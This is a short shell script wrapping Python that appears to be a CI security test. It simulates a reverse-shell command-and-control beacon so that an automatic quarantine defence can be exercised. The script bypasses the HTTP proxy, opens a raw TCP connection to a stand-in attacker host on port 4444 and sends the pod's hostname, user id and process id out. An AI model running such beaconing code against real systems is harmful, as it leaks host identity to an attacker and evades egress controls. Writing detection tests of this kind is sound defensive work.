#!/bin/sh
set -u

echo "[attack-reverse-shell] Simulating reverse-shell C2 beacon bypassing HTTP_PROXY..."
echo "[attack-reverse-shell] Opening raw TCP socket to attacker-c2.ci-system.svc.cluster.local:4444..."

python3 - <<'PY'
import os
import socket
import subprocess
import time

host = "attacker-c2.ci-system.svc.cluster.local"
port = 4444

with socket.create_connection((host, port), timeout=10) as sock:
    banner = sock.recv(1024).decode("utf-8", errors="replace").strip()
    print(f"[attack-reverse-shell] Connected! C2 banner: {banner}")
    who = subprocess.check_output(["id"]).decode("utf-8").strip()
    hostname = socket.gethostname()
    msg = f"beacon pod={hostname} uid={who} pid={os.getpid()}\n"
    sock.sendall(msg.encode("utf-8"))
    print(f"[attack-reverse-shell] Sent beacon: {msg.strip()}")
    print("[attack-reverse-shell] Holding C2 channel open for 12s (gives Auto-Quarantine time to strike)...")
    time.sleep(12)

print("[attack-reverse-shell] Beacon session ended.")
PY
